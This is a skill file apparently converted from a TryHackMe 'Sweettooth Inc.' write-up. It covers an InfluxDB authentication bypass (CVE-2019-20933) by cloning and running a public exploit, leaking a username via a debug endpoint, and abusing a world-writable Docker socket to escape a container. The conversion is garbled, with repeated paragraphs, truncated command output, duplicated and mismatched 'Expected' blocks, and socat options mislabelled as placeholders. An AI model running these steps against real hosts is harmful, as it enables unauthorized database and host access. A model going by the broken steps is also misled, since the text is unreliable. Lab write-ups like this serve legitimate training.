---
id: challenge-sweettooth-inc-2375df
name: Sweettooth Inc.
description: Welcome to my another writeup! In this TryHackMe Sweettooth Inc. room, there are tons of stuff that's worth learning! Without further ado, let's dive in.
category: web
triggers: [sweettooth inc., authentication_bypass, tryhackme, sweettooth, inc.]
tools: [curl, socat, python, file, git, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-4f89979fe673
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Sweettooth Inc.

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-4f89979fe673.json` (`TECH-E462D42138AD0294`)
**Source validation:** `imported`

## When to use

- Sweettooth Inc.
- authentication_bypass
- TryHackMe

## Steps

### 1. InfluxDB on Port 8086

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.] └─# influx -host $RHOSTS -port 8086 Connected to http://{target_ip}:8086 version 1.3.0 InfluxDB shell version: 1.6.7~rc0 > use _internal ERR: unable to parse authentication credentials DB does not exist!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.] └─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py _____ __ _ _____ ____ ______ _ _ _ |_ _| / _| | | __ \| _ \ | ____| | | (_) | | | _ __ | |_| |_ ___ __ | | | |_) | | |__ __ ___ __ | | ___ _| |_ | | | '_ \| _| | | | \ \/ / | | | _ path to username file (default: users.txt): o5yY6yya Host vulnerable !!! Databases: 1) _internal 2) creds 3) docker 4) tanks 5) mixer .quit to exit ... [o5yY6yya@{target_ip}] Database: 4 Starting InfluxDB shel

### 2. InfluxDB on Port 8086 (command 2)

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo Documented artifact: ┌──(root🌸siunam)-[/opt] └─# git clone https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933.git ┌──(root🌸siunam)-[/opt] └─# cd InfluxDB-Exploit-CVE-2019-20933;pip install -r requirements.txt

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.] └─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py _____ __ _ _____ ____ ______ _ _ _ |_ _| / _| | | __ \| _ \ | ____| | | (_) | | | _ __ | |_| |_ ___ __ | | | |_) | | |__ __ ___ __ | | ___ _| |_ | | | '_ \| _| | | | \ \/ / | | | _ path to username file (default: users.txt): o5yY6yya Host vulnerable !!! Databases: 1) _internal 2) creds 3) docker 4) tanks 5) mixer .quit to exit ... [o5yY6yya@{target_ip}] Database: 4 Starting InfluxDB shel

### 3. InfluxDB on Port 8086 (command 3)

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.] └─# curl http://$RHOSTS:8086/debug/requests { "o5yY6yya:127.0.0.1": {"writes":2,"queries":2} }

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.] └─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py _____ __ _ _____ ____ ______ _ _ _ |_ _| / _| | | __ \| _ \ | ____| | | (_) | | | _ __ | |_| |_ ___ __ | | | |_) | | |__ __ ___ __ | | ___ _| |_ | | | '_ \| _| | | | \ \/ / | | | _ path to username file (default: users.txt): o5yY6yya Host vulnerable !!! Databases: 1) _internal 2) creds 3) docker 4) tanks 5) mixer .quit to exit ... [o5yY6yya@{target_ip}] Database: 4 Starting InfluxDB shel

### 4. uzJk6Ry98d8C to root

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and Documented artifact: uzJk6Ry98d8C@35258b0ca129:/tmp/docker$ ls -lah /run/docker.sock srw-rw-rw- 1 root influxdb 0 Sep 11 06:00 /run/docker.sock uzJk6Ry98d8C@35258b0ca129:/tmp/docker$ ls -lah /var/run/docker.sock srw-rw-rw- 1 root influxdb 0 Sep 11 06:00 /var/run/docker.sock

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah [...] -rwxrwxr-x 1 root root 88 Jul 8 2017 entrypoint.sh [...] -rwxr-xr-x 1 root root 5.0K May 18 2021 initializeandquery.sh ... uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json [{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/d

### 5. uzJk6Ry98d8C to root (command 2)

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and

```bash
socat TCP-LISTEN:8080,reuseaddr,fork UNIX-CLIENT:/var/run/docker.sock &

# query each 5 seconds and write docker statistics to database
while true; do
  curl -o /dev/null -G http://localhost:8086/query?pretty=true --data-urlencode "q=show databases" --data-urlencode "u=o5yY6yya" --data-urlencode "p={Redacted}"
  sleep 5
  response="$(curl localhost:8080/containers/json)"
  containername=`(jq '.[0].Names' <<< "$response") | jq .[0] | grep -Eo "[a-zA-Z]+"`
  status=`jq '.[0].State' <<< "$response"`
  influx -username o5yY6yya -password {Redacted} -execute "insert into docker.autogen stats containername=\"$containername\",stats=\"$status\""
done
```

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah [...] -rwxrwxr-x 1 root root 88 Jul 8 2017 entrypoint.sh [...] -rwxr-xr-x 1 root root 5.0K May 18 2021 initializeandquery.sh ... uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json [{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/d

### 6. uzJk6Ry98d8C to root (command 3)

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and Documented artifact: [ { "Id": "35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a", "Names": [ "/sweettoothinc" ], "Image": "sweettoothinc:latest", "ImageID": "sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e", "Command": "/bin/bash -c 'chmod a+rw /var/run/docker.sock && service ssh start & /bin/su uzJk6Ry98d8C -c '/initializeandquery.sh & /entrypoint.sh influxd''", "Created": 1662876080, "Ports": [ { "IP": "0.0.0.0", "PrivatePort": 22, "PublicPort": 2222, 

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah [...] -rwxrwxr-x 1 root root 88 Jul 8 2017 entrypoint.sh [...] -rwxr-xr-x 1 root root 5.0K May 18 2021 initializeandquery.sh ... uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json [{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/d

## Placeholders to review

`LISTEN`, `UNIX`, `CLIENT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
